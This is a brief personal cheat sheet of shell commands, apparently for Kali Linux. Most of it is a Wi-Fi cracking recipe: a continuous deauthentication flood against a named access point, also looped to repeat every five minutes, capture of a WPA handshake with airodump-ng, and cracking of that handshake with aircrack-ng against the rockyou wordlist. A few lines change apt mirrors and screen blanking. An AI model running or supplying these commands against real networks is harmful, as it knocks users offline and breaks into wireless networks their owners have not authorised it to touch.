```
aireplay-ng -0 0 -a  82:94:10:A2:C7:4C  wlan0mon -D


airmon-ng start wlan0
airmon-ng stop wlan0mon


airodump-ng wlan0mon

airodump-ng -w /root/wp/a -c 1 --bssid 82:94:10:A2:C7:4C  wlan0mon

aircrack-ng -w /root/dict/rockyou.txt '/root/wp/a-16.cap'

ps aux


cat *.txt | sort -u > merged.txt

```

```
while true;do timeout -s INT 5s aireplay-ng -0 0 -a  82:94:10:A2:C7:4C  wlan0mon -D ;sleep 300s;done

sed -i "s@http://http.kali.org/kali@https://mirrors.tuna.tsinghua.edu.cn/kali@g" /etc/apt/sources.list

```

```
xset s off
xset s noblank
xset -dpms
```
